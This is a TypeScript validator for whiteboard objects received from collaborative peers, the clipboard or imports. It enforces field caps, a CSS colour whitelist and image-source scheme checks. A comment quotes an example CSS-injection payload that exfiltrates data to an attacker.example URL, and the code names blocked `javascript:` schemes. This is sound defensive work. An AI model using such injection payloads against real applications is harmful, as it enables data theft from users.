/**
 * Shared runtime validator for WhiteboardObject shapes.
 *
 * This is the single trust boundary for any path that ingests an
 * object from an untrusted source — Supabase Realtime peers (a
 * compromised account / mismatched client version / browser extension
 * injecting traffic), the system clipboard, drag-and-drop, JSON import,
 * etc. Both `use-canvas-room.ts` and `clipboard.ts` route through this
 * function so a payload that the realtime layer would reject also gets
 * rejected at paste time, and vice versa.
 *
 * Returns the value typed as WhiteboardObject if and only if every
 * required field is present, well-typed, and within the per-field caps
 * documented below. Anything that fails is dropped silently — callers
 * are responsible for swallowing nulls and continuing with the rest of
 * a batch (we never want one hostile entry to lose an entire paste /
 * patch).
 */

import type { WhiteboardObject, WhiteboardObjectKind } from "@/lib/stores/workspace-types";
import { hasControlOrBidi } from "@/lib/realtime/sanitize";
import { isImageCrop } from "./image-crop";
import { MAX_STAMP_PEOPLE, MAX_STAMPS_EACH } from "./stamps";

/** Whitelist of valid WhiteboardObjectKind values. Hostile peers can
 * send any string for `type`; without this set, a "type: 'pwned'"
 * payload would pass validation and reach the workspace store as an
 * unrenderable ghost row. Keep in sync with the WhiteboardObjectKind
 * union in workspace-types.ts. */
export const VALID_OBJECT_TYPES: ReadonlySet<WhiteboardObjectKind> = new Set<WhiteboardObjectKind>([
  "sticky",
  "rect",
  "ellipse",
  "diamond",
  "triangle",
  "line",
  "arrow",
  "connector",
  "text",
  "freehand",
  "image",
  "frame",
  "embed",
  "card",
  "kanban",
  "timer",
  "voting",
  // Post-launch additions — keep in sync with WhiteboardObjectKind.
  // Without these, peer-broadcast patches for the new types are
  // silently rejected by isValidPatch() and realtime breaks for
  // every user collaborating on a board that contains them.
  "table",
  "mindMapNode",
  "diagramShape",
]);

/** Connector routing whitelist — must match ConnectorRouting in workspace-types.ts. */
const VALID_CONNECTOR_ROUTING: ReadonlySet<string> = new Set(["straight", "orthogonal", "curved"]);

// ─── Per-field caps for incoming peer payloads ─────────────────────
// Hostile peers can send `{content: "A".repeat(50_000_000)}` and blow
// every receiver's localStorage quota. These caps reject such payloads
// before they reach the workspace store. Numbers chosen to be > any
// legitimate user-typed value but small enough that a 10k-object board
// stays well under localStorage's ~5 MB ceiling.
export const MAX_ID_LEN = 200;
export const MAX_TEXT_LEN = 50_000; // sticky/text/shape inner content + card description
export const MAX_TITLE_LEN = 2_000; // card title / frame label / voting question / etc.
export const MAX_SHORT_LEN = 200; // assignee, alt, status, status keys, etc.
export const MAX_COLOR_LEN = 64; // hex / rgba / css colour name
/** `createdByName`: a display name, cut as lib/whiteboard/object-author cuts it. */
export const MAX_AUTHOR_NAME_LEN = 40;
export const MAX_TAG_LEN = 64;
export const MAX_TAGS_PER_OBJ = 16;
export const MAX_COORD = 1e7; // anything outside ±10M world units is hostile
/** Rotation clamp — anything beyond ±3 full turns is hostile / nonsense.
 * Without the cap, `rotation: 1e8` deg passes Number.isFinite and the
 * renderer's matrix math hits floating-point precision cliffs. */
export const MAX_ROTATION_DEG = 1080;
/** A sticky's stamped dot-vote count (`dotVotes`, lib/whiteboard/dot-vote). */
export const MAX_DOT_VOTES = 999;
/** Version cap — must fit in a uint32 so a hostile peer can't send
 * Number.MAX_SAFE_INTEGER and lock an object forever (no future write
 * can win the LWW comparison). 2^32 is plenty for a per-object monotonic
 * counter — at 1 bump/ms that's 49 days of continuous edits. */
export const MAX_VERSION = 0xffffffff;

/** Helper: validate an optional string ≤ cap. Empty strings ARE valid
 * (callers requiring non-empty must check separately) — except where
 * explicitly noted, like `sourceRef.tool` / `sourceRef.entityId` where
 * an empty string is meaningless and a hostile peer could use empty
 * strings to bypass cross-tool entity validation. */
const optStr = (v: unknown, cap = MAX_SHORT_LEN): boolean =>
  v === undefined || (typeof v === "string" && v.length <= cap);

/** Helper: optional string that, when present, must be NON-EMPTY. */
const optStrNonEmpty = (v: unknown, cap = MAX_SHORT_LEN): boolean =>
  v === undefined || (typeof v === "string" && v.length > 0 && v.length <= cap);

/** Helper: validate an optional finite-number with optional bounds. */
/** Absent, or a place on an object's box: across and down it, 0 to 1. */
const optSpot = (v: unknown): boolean =>
  v === undefined ||
  (Array.isArray(v) && v.length === 2 && v.every((n) => typeof n === "number" && n >= 0 && n <= 1));
const optNum = (v: unknown, min = -MAX_COORD, max = MAX_COORD): boolean =>
  v === undefined || (typeof v === "number" && Number.isFinite(v) && v >= min && v <= max);

/**
 * SECURITY: strict CSS color whitelist. Object-renderer.tsx interpolates
 * these values into inline style declarations (`style={{ background: o.color,
 * color: o.textColor, stroke: ..., fill: ... }}`). React's inline-style API
 * does NOT sanitize CSS values, so a peer broadcasting
 *   color: "red; background-image: url(http://attacker.example/?steal=...)"
 * would inject a real `background-image` declaration via the `;` boundary —
 * silently exfiltrating data when the browser fetches the URL. CSS
 * `expression()` / `-moz-binding` are dead in modern browsers, but URL
 * fetches still work. Accept only the canonical CSS color forms:
 *   - `#rgb`, `#rrggbb`, `#rgba`, `#rrggbbaa`
 *   - `rgb()/rgba()/hsl()/hsla()` with only numbers, percentages, commas,
 *     whitespace inside
 *   - named-color tokens (letters only, capped at 32 chars — long enough
 *     for "lightgoldenrodyellow")
 * Anything else (including `transparent`, `currentColor`, gradients,
 * `var(--foo)`) returns false; callers should fall back to a safe default.
 */
export const SAFE_CSS_COLOR_RE =
  /^(?:#[0-9a-fA-F]{3,8}|rgba?\([0-9.,%\s]+\)|hsla?\([0-9.,%\s]+\)|[a-zA-Z]{1,32})$/;

/** Helper: optional CSS color field. Allows undefined; otherwise must be
 * a string ≤ MAX_COLOR_LEN AND match the strict whitelist. Empty string
 * is treated as undefined (caller falls back to default). */
const optColor = (v: unknown): boolean => {
  if (v === undefined) return true;
  if (typeof v !== "string") return false;
  if (v.length === 0) return true;
  if (v.length > MAX_COLOR_LEN) return false;
  return SAFE_CSS_COLOR_RE.test(v.trim());
};

/** A stamp's emoji: a few characters, so a newer client's own passes too. */
const MAX_STAMP_LEN = 16;

/** Stamps by person (lib/whiteboard/stamps): few enough people, each with a few emoji, a count and maybe a name. */
function isStamps(v: unknown): boolean {
  if (!v || typeof v !== "object" || Array.isArray(v)) return false;
  const people = Object.entries(v as Record<string, unknown>);
  if (people.length > MAX_STAMP_PEOPLE) return false;
  return people.every(([id, slot]) => {
    if (id.length === 0 || id.length > MAX_ID_LEN || id === "__proto__") return false;
    if (!slot || typeof slot !== "object" || Array.isArray(slot)) return false;
    const { e, at, n } = slot as Record<string, unknown>;
    if (typeof at !== "number" || !Number.isInteger(at) || at < 0 || at > MAX_VERSION) return false;
    if (!Array.isArray(e) || e.length > MAX_STAMPS_EACH) return false;
    if (e.some((x) => typeof x !== "string" || x.length === 0 || x.length > MAX_STAMP_LEN)) {
      return false;
    }
    // A name by the maker's rules (createdByName).
    if (n === undefined) return true;
    return (
      typeof n === "string" &&
      n.length > 0 &&
      n.length <= MAX_AUTHOR_NAME_LEN &&
      !hasControlOrBidi(n)
    );
  });
}

/** Kinds where w/h represent endpoint deltas rather than bbox size. For
 * line/arrow, dx/dy may be 0 (vertical line of zero horizontal span);
 * for connector, w/h are typically ignored entirely. All other kinds
 * MUST have positive w/h — division-by-zero in fitToRect, NaN scale in
 * resize handles, and zero-area hit-test bugs trace back to w === 0. */
const ZERO_SIZE_OK: ReadonlySet<string> = new Set(["line", "arrow", "connector"]);

/** The least width or height a stroke is sent with. */
const HAIR = 0.01;

/**
 * `o` as a room takes it: a pen stroke held straight and level has no
 * height (an upright one no width), and isValidObject refuses a flat
 * object, so it goes a hair thick. Anything else is as it was.
 */
export function neverFlat(o: WhiteboardObject): WhiteboardObject {
  if (o.type !== "freehand" || (o.w > 0 && o.h > 0)) return o;
  return { ...o, w: Math.max(o.w, HAIR), h: Math.max(o.h, HAIR) };
}

/**
 * Validate a runtime payload as a WhiteboardObject. Returns a type
 * predicate — callers can use `if (isValidObject(o)) o.fooField` and the
 * compiler narrows.
 *
 * This is the SHARED check imported by both the realtime patch handler
 * and the clipboard / drag-drop ingest. Keep validation pure (no
 * side-effects, no logging) so it's safe to run on a hot path.
 */
export function isValidObject(o: unknown): o is WhiteboardObject {
  if (!o || typeof o !== "object") return false;
  const r = o as Record<string, unknown>;
  // R5: line/arrow/connector store ENDPOINT DELTAS in w/h. A line dragged
  // upward-leftward has negative dx/dy. The previous `r.w < 0` rejection
  // silently dropped those patches at ingest, so peers' upward-leftward
  // lines vanished. Allow negative w/h for ZERO_SIZE_OK kinds; positive-
  // only check still applies to shapes via the later guard.
  const isDeltaKind = ZERO_SIZE_OK.has(r.type as string);
  if (
    typeof r.id !== "string" ||
    r.id.length === 0 ||
    r.id.length > MAX_ID_LEN ||
    typeof r.boardId !== "string" ||
    r.boardId.length === 0 ||
    r.boardId.length > MAX_ID_LEN ||
    typeof r.type !== "string" ||
    !VALID_OBJECT_TYPES.has(r.type as WhiteboardObjectKind) ||
    typeof r.x !== "number" ||
    !Number.isFinite(r.x) ||
    Math.abs(r.x) > MAX_COORD ||
    typeof r.y !== "number" ||
    !Number.isFinite(r.y) ||
    Math.abs(r.y) > MAX_COORD ||
    typeof r.w !== "number" ||
    !Number.isFinite(r.w) ||
    (!isDeltaKind && r.w < 0) ||
    Math.abs(r.w) > MAX_COORD ||
    typeof r.h !== "number" ||
    !Number.isFinite(r.h) ||
    (!isDeltaKind && r.h < 0) ||
    Math.abs(r.h) > MAX_COORD ||
    typeof r.z !== "number" ||
    !Number.isFinite(r.z) ||
    Math.abs(r.z) > 1e9 ||
    typeof r.version !== "number" ||
    !Number.isInteger(r.version) ||
    r.version < 0 ||
    r.version > MAX_VERSION
  )
    return false;
  // For all shape kinds (everything except line/arrow/connector), w and h must
  // be strictly positive. Zero-width/height objects produce division-by-zero
  // in fitToRect, NaN scaling in resize handles, and degenerate hit-test
  // rectangles that swallow pointer events board-wide.
  if (!isDeltaKind) {
    if (r.w <= 0 || r.h <= 0) return false;
  }
  // Common optional base fields.
  if (r.rotation !== undefined) {
    if (
      typeof r.rotation !== "number" ||
      !Number.isFinite(r.rotation) ||
      r.rotation < -MAX_ROTATION_DEG ||
      r.rotation > MAX_ROTATION_DEG
    )
      return false;
  }
  if (r.locked !== undefined && typeof r.locked !== "boolean") return false;
  if (!optStr(r.groupId, MAX_ID_LEN)) return false;
  if (!optStr(r.frameId, MAX_ID_LEN)) return false;
  if (!optStr(r.updatedBy, MAX_ID_LEN)) return false;
  if (!optStr(r.createdBy, MAX_ID_LEN)) return false;
  // Who wrote it, for display: a name by presence's rules (one line, no
  // control or bidi characters, which could make it read as someone
  // else's), cut short. Optional, so an old client's objects pass.
  if (r.createdByName !== undefined) {
    if (typeof r.createdByName !== "string") return false;
    if (r.createdByName.length === 0 || r.createdByName.length > MAX_AUTHOR_NAME_LEN) return false;
    if (hasControlOrBidi(r.createdByName)) return false;
  }
  if (!optStr(r.updatedAt, MAX_SHORT_LEN)) return false;
  if (!optStr(r.createdAt, MAX_SHORT_LEN)) return false;
  if (r.tags !== undefined) {
    if (!Array.isArray(r.tags)) return false;
    if (r.tags.length > MAX_TAGS_PER_OBJ) return false;
    for (const t of r.tags) {
      if (typeof t !== "string" || t.length === 0 || t.length > MAX_TAG_LEN) return false;
    }
  }
  if (r.sourceRef !== undefined) {
    if (!r.sourceRef || typeof r.sourceRef !== "object") return false;
    const sr = r.sourceRef as Record<string, unknown>;
    // Empty string here is meaningless and could be used to side-step
    // a downstream "linked to tool X / entity Y" lookup. Require
    // non-empty when present.
    if (!optStrNonEmpty(sr.tool, MAX_SHORT_LEN) || !optStrNonEmpty(sr.entityId, MAX_ID_LEN))
      return false;
  }
  if (r.stamps !== undefined && !isStamps(r.stamps)) return false;
  // SECURITY: every CSS color field flows into an inline `style={{ ... }}`
  // declaration in object-renderer.tsx — without the strict whitelist a
  // hostile realtime peer could inject extra CSS properties (background-
  // image url for data exfiltration) past a value-terminating `;`.
  if (!optColor(r.color)) return false;
  if (!optColor(r.stroke)) return false;
  if (!optColor(r.fill)) return false;
  if (!optColor(r.textColor)) return false;
  // A shape's text colour (its "A").
  if (!optColor(r.contentColor)) return false;
  // fontFamily reaches inline styles too. CSS injection here is less
  // dangerous (font-family doesn't accept url()), but a value like
  // `serif; background-image: url(...)` still works. Restrict to a
  // safe CSS identifier list: letters / digits / dashes / spaces /
  // quotes / commas — covers `"Helvetica Neue", system-ui, sans-serif`
  // while rejecting `;` / `{` / `}` / `(` / `)`.
  if (r.fontFamily !== undefined) {
    if (typeof r.fontFamily !== "string" || r.fontFamily.length > MAX_SHORT_LEN) return false;
    if (r.fontFamily.length > 0 && !/^[a-zA-Z0-9 ,\-_"']+$/.test(r.fontFamily)) return false;
  }
  if (!optNum(r.strokeWidth, 0, 1000)) return false;
  if (!optNum(r.fontSize, 0, 1000)) return false;
  if (!optNum(r.fontWeight, 0, 1000)) return false;
  if (r.dashed !== undefined && typeof r.dashed !== "boolean") return false;
  if (!optStr(r.content, MAX_TEXT_LEN)) return false;
  // Type-specific field validation. A hostile peer can send
  // `{type:"timer", durationSec:"hello"}` — the base check passes but
  // the timer renderer assumes durationSec is a finite number. We
  // reject malformed type-specific fields here so the workspace store
  // never sees garbage values.
  switch (r.type) {
    case "sticky":
      // A dot vote's count, as its reveal stamped it (lib/whiteboard/dot-vote):
      // optional, so an old client's stickies pass, and a whole number up to
      // MAX_DOT_VOTES. A stamp of 0 is written as no key at all.
      if (
        r.dotVotes !== undefined &&
        (typeof r.dotVotes !== "number" ||
          !Number.isInteger(r.dotVotes) ||
          r.dotVotes < 0 ||
          r.dotVotes > MAX_DOT_VOTES)
      )
        return false;
      // Its writer's room id while it is private (lib/whiteboard/private-
      // writing): optional, so an old client's stickies pass, and an id.
      if (!optStrNonEmpty(r.privateBy, MAX_ID_LEN)) return false;
      break;
    case "text":
      // content was already validated above.
      if (r.autoWidth !== undefined && typeof r.autoWidth !== "boolean") return false;
      break;
    case "timer":
      if (
        typeof r.durationSec !== "number" ||
        !Number.isFinite(r.durationSec) ||
        r.durationSec < 0 ||
        r.durationSec > 86_400
      )
        return false;
      if (r.running !== undefined && typeof r.running !== "boolean") return false;
      if (
        r.startedAt !== undefined &&
        (typeof r.startedAt !== "number" || !Number.isFinite(r.startedAt))
      )
        return false;
      if (
        r.remainingSec !== undefined &&
        (typeof r.remainingSec !== "number" || !Number.isFinite(r.remainingSec))
      )
        return false;
      if (!optStr(r.label, MAX_TITLE_LEN)) return false;
      break;
    case "voting":
      if (typeof r.question !== "string" || r.question.length > MAX_TITLE_LEN) return false;
      if (!Array.isArray(r.options)) return false;
      if (r.options.length > 50) return false; // cap option count
      if (r.options.some((opt: unknown) => typeof opt !== "string" || (opt as string).length > 100))
        return false;
      // CRITICAL: votes must be a plain object, not an Array. Arrays
      // pass `typeof === "object"` AND are non-null, so without the
      // explicit Array.isArray guard a hostile peer can send
      // `votes: ["a","b",...]` whose Object.entries() coerces indices
      // into string keys and pollutes the vote map.
      if (typeof r.votes !== "object" || r.votes === null || Array.isArray(r.votes)) return false;
      {
        const voteEntries = Object.entries(r.votes as Record<string, unknown>);
        if (voteEntries.length > 5_000) return false; // sane cap for vote count
        for (const [k, v] of voteEntries) {
          if (typeof k !== "string" || k.length === 0 || k.length > MAX_ID_LEN) return false;
          if (typeof v !== "string" || v.length > 100) return false;
        }
      }
      if (typeof r.revealed !== "boolean") return false;
      // Its round: optional, so an old client's votes pass; a whole
      // number, capped like a version so nobody can lock a vote in a
      // round no other can pass.
      if (
        r.round !== undefined &&
        (typeof r.round !== "number" ||
          !Number.isInteger(r.round) ||
          r.round < 0 ||
          r.round > MAX_VERSION)
      )
        return false;
      break;
    case "card":
      if (typeof r.title !== "string" || r.title.length > MAX_TITLE_LEN) return false;
      if (!optStr(r.description, MAX_TEXT_LEN)) return false;
      if (!optStr(r.assignee, MAX_SHORT_LEN)) return false;
      if (!optStr(r.due, MAX_SHORT_LEN)) return false;
      if (
        r.points !== undefined &&
        (typeof r.points !== "number" ||
          !Number.isFinite(r.points) ||
          r.points < 0 ||
          r.points > 1_000_000)
      )
        return false;
      if (!optStr(r.status, MAX_SHORT_LEN)) return false;
      // r.color was validated above.
      break;
    case "kanban":
      if (typeof r.label !== "string" || r.label.length > MAX_TITLE_LEN) return false;
      if (!Array.isArray(r.columns)) return false;
      if (r.columns.length > 20) return false;
      if (
        r.columns.some(
          (c: unknown) => typeof c !== "string" || (c as string).length > MAX_SHORT_LEN
        )
      )
        return false;
      if (r.columnLabels !== undefined) {
        if (!Array.isArray(r.columnLabels)) return false;
        if (r.columnLabels.length > 20) return false;
        if (
          (r.columnLabels as unknown[]).some(
            (c) => typeof c !== "string" || (c as string).length > MAX_SHORT_LEN
          )
        )
          return false;
      }
      // Its columns' limits: a plain object, as a vote's ballots must be.
      if (r.limits !== undefined) {
        if (typeof r.limits !== "object" || r.limits === null || Array.isArray(r.limits))
          return false;
        const limits = Object.entries(r.limits as Record<string, unknown>);
        if (limits.length > 20) return false;
        for (const [key, n] of limits) {
          if (key.length > MAX_SHORT_LEN) return false;
          if (typeof n !== "number" || !Number.isInteger(n) || n < 1 || n > 999) return false;
        }
      }
      break;
    case "connector":
      if (typeof r.fromId !== "string" || r.fromId.length === 0 || r.fromId.length > MAX_ID_LEN)
        return false;
      if (typeof r.toId !== "string" || r.toId.length === 0 || r.toId.length > MAX_ID_LEN)
        return false;
      // Self-loop connectors are degenerate — routing math divides by
      // (toPos - fromPos) and produces NaN coords. Reject them at
      // ingest so they never reach the renderer.
      if (r.fromId === r.toId) return false;
      // CSS color whitelist — see optColor docs for why a bare length
      // check is insufficient on fields that flow into inline styles.
      if (
        typeof r.stroke !== "string" ||
        !SAFE_CSS_COLOR_RE.test(r.stroke.trim()) ||
        r.stroke.length > MAX_COLOR_LEN
      )
        return false;
      if (
        typeof r.strokeWidth !== "number" ||
        !Number.isFinite(r.strokeWidth) ||
        r.strokeWidth < 0 ||
        r.strokeWidth > 1000
      )
        return false;
      if (!optStr(r.label, MAX_TITLE_LEN)) return false;
      // Routing must match the ConnectorRouting union. Without this
      // check, a hostile `routing: "spiral"` reaches the connector
      // renderer which has no switch-default and silently produces an
      // empty path.
      if (typeof r.routing !== "string" || !VALID_CONNECTOR_ROUTING.has(r.routing)) return false;
      if (!optNum(r.bend, -10_000, 10_000)) return false;
      break;
    case "freehand":
      if (!Array.isArray(r.points)) return false;
      if (r.points.length > 10_000) return false;
      // Freehand points are flat [x0,y0,x1,y1,...] — odd-length arrays
      // produce a trailing orphan coord that the SVG path builder
      // renders as garbage (or NaN). Reject at ingest.
      if (r.points.length % 2 !== 0) return false;
      if ((r.points as unknown[]).some((p) => typeof p !== "number" || !Number.isFinite(p)))
        return false;
      // A highlighter's see-through ink. Never under 0.1, so no peer can
      // put an invisible stroke on the board.
      if (!optNum(r.opacity, 0.1, 1)) return false;
      break;
    case "image":
    case "embed":
      if (typeof r.src !== "string") return false;
      if (r.src.length > 8 * 1024 * 1024) return false; // 8 MB data URL cap
      // SECURITY: scheme whitelist — same rules as clipboard.ts /
      // object-renderer.tsx so the realtime ingest path can't smuggle
      // `javascript:` / `data:text/html` / `data:image/svg+xml` past
      // the per-renderer guards (the renderer DOES filter, but
      // defense-in-depth means a future renderer change can't
      // accidentally trust an unvalidated src). Allow http/https and
      // raster-image data URLs; reject everything else.
      {
        const trimmedSrc = r.src.trim();
        if (trimmedSrc.length > 0) {
          const safeScheme =
            /^https?:\/\//i.test(trimmedSrc) ||
            /^data:image\/(?:png|jpe?g|webp|gif|avif)[;,]/i.test(trimmedSrc);
          if (!safeScheme) return false;
        }
      }
      if (!optStr(r.alt, MAX_TITLE_LEN)) return false;
      if (r.fit !== undefined && r.fit !== "cover" && r.fit !== "contain") return false;
      if (!optNum(r.opacity, 0.1, 1)) return false;
      if (r.crop !== undefined && !isImageCrop(r.crop)) return false;
      if (r.type === "embed") {
        // Embed kind must be a known value (used to route iframe normalisation).
        if (
          r.kind !== undefined &&
          r.kind !== "youtube" &&
          r.kind !== "figma" &&
          r.kind !== "loom" &&
          r.kind !== "generic"
        )
          return false;
      }
      break;
    case "frame":
      if (!optStr(r.label, MAX_TITLE_LEN)) return false;
      // The colour its new stickies take: inline style, so the whitelist.
      if (!optColor(r.stickyColor)) return false;
      if (!optNum(r.order)) return false;
      break;
    case "rect":
    case "ellipse":
    case "diamond":
    case "triangle":
      // A variant this version doesn't know draws as its rectangle, so any
      // short word will do.
      if (!optStr(r.variant, 32)) return false;
      if (!optNum(r.opacity, 0.1, 1)) return false;
      break;
    case "line":
    case "arrow":
      if (!optStr(r.label, MAX_TITLE_LEN)) return false;
      if (!optStr(r.fromId, MAX_ID_LEN) || !optStr(r.toId, MAX_ID_LEN)) return false;
      if (!optSpot(r.fromAt) || !optSpot(r.toAt)) return false;
      break;
    case "table":
      // `rows` is a 2D string grid; require rectangular shape (same
      // column count per row) so the renderer's per-row map() doesn't
      // crash on a jagged array a hostile peer constructed.
      if (!Array.isArray(r.rows)) return false;
      if (r.rows.length > 500) return false; // sane row cap
      {
        let cols = -1;
        for (const row of r.rows as unknown[]) {
          if (!Array.isArray(row)) return false;
          if (row.length > 50) return false; // sane col cap
          if (cols === -1) cols = row.length;
          else if (row.length !== cols) return false;
          for (const cell of row as unknown[]) {
            if (typeof cell !== "string") return false;
            if ((cell as string).length > MAX_TEXT_LEN) return false;
          }
        }
        if (r.columnFractions !== undefined) {
          if (!Array.isArray(r.columnFractions)) return false;
          if ((r.columnFractions as unknown[]).length !== cols) return false;
          for (const f of r.columnFractions as unknown[]) {
            if (typeof f !== "number" || !Number.isFinite(f) || f < 0 || f > 1) return false;
          }
        }
      }
      if (r.headerRow !== undefined && typeof r.headerRow !== "boolean") return false;
      // Not held to the text's shape: a client that doesn't know the
      // colours adds rows and columns without them.
      if (r.cellColors !== undefined) {
        if (!Array.isArray(r.cellColors) || r.cellColors.length > 500) return false;
        for (const row of r.cellColors as unknown[]) {
          if (!Array.isArray(row) || row.length > 50) return false;
          for (const c of row as unknown[]) {
            if (typeof c !== "string" || c.length > MAX_COLOR_LEN) return false;
            if (c.length > 0 && !SAFE_CSS_COLOR_RE.test(c.trim())) return false;
          }
        }
      }
      if (r.borderColor !== undefined) {
        if (typeof r.borderColor !== "string" || r.borderColor.length > MAX_COLOR_LEN) return false;
        if (r.borderColor.length > 0 && !SAFE_CSS_COLOR_RE.test(r.borderColor.trim())) return false;
      }
      break;
    case "mindMapNode":
      if (typeof r.text !== "string" || r.text.length > MAX_TEXT_LEN) return false;
      if (
        typeof r.mindMapId !== "string" ||
        r.mindMapId.length === 0 ||
        r.mindMapId.length > MAX_ID_LEN
      )
        return false;
      if (r.parentNodeId !== undefined) {
        if (
          typeof r.parentNodeId !== "string" ||
          r.parentNodeId.length === 0 ||
          r.parentNodeId.length > MAX_ID_LEN
        )
          return false;
        // A node cannot be its own parent. The layout walker assumes
        // an acyclic tree; a self-loop would infinite-recurse on
        // expand. Cross-node cycles are detected when the layout runs;
        // here we cheap-guard the self-loop only.
        if (r.parentNodeId === r.id) return false;
      }
      if (r.collapsed !== undefined && typeof r.collapsed !== "boolean") return false;
      // One this version doesn't know lays out to the right, so any name passes.
      if (!optStr(r.layout, 32) || !optStr(r.side, 32)) return false;
      // `color` was validated above by the shared optColor pass.
      break;
    case "diagramShape":
      if (typeof r.kind !== "string" || r.kind.length === 0 || r.kind.length > MAX_SHORT_LEN)
        return false;
      if (typeof r.label !== "string" || r.label.length > MAX_TITLE_LEN) return false;
      // `fill` / `stroke` validated by shared optColor pass above.
      break;
  }
  return true;
}
